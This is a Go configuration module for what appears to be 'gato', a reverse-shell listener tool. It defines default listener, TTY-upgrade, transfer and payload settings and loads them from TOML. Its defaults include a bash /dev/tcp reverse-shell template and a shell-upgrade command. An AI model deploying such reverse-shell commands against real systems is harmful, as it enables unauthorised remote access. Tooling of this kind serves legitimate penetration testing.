package config

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"

	"github.com/0xMoonrise/gato/internal/log"
	"github.com/BurntSushi/toml"
)

const ConfigFilename = `config.toml`
const VERSION = "0.0.2"

type Config struct {
	Listener  ListenerConfig  `toml:"listener"`
	Interface InterfaceConfig `toml:"interface"`
	Shell     ShellConfig     `toml:"shell"`
	Transfer  TransferConfig  `toml:"transfer"`
	Rever     ReverConfig     `toml:"revers"`
	Log       *log.Logger
}

type ListenerConfig struct {
	Host string `toml:"host"`
	Port string `toml:"port"`
}

type InterfaceConfig struct {
	Name string `toml:"name"`
}

type ShellConfig struct {
	Recipe []string `toml:"recipe"`
}

type TransferConfig struct {
	Timeout   int    `toml:"timeout"`
	PortStart string `toml:"port_start"`
}

type ReverConfig struct {
	Selected int      `toml:"selected"`
	Revers   []string `toml:"revers"`
}

func DefaultConfig() *Config {
	return &Config{
		Listener: ListenerConfig{
			Host: "0.0.0.0",
			Port: "9001",
		},
		Interface: InterfaceConfig{
			Name: "eth0",
		},
		Shell: ShellConfig{
			Recipe: []string{"script -qc /bin/bash /dev/null"},
		},
		Transfer: TransferConfig{
			Timeout:   30,
			PortStart: "0",
		},
		Rever: ReverConfig{
			Selected: 0,
			Revers:   []string{"bash -i >& /dev/tcp/%s/%s 0>&1"},
		},
		Log: log.NewLogger(log.INFO),
	}
}

func Load(path string) (*Config, error) {
	cfg := DefaultConfig()

	locations := []string{
		ConfigFilename,
		filepath.Join(os.Getenv("HOME"), ".config", "gato", ConfigFilename),
		filepath.Join("etc", "gato", ConfigFilename),
	}

	for _, loc := range locations {
		if _, err := os.Stat(loc); err == nil {
			path = loc
			break
		}
	}

	if _, err := toml.DecodeFile(path, cfg); err != nil {
		if !errors.Is(err, os.ErrNotExist) {
			return cfg, fmt.Errorf("error loading config: %w", err)
		}
		cfg.Log.Warning("No config file was loaded, using default config")
	}

	return cfg, nil
}
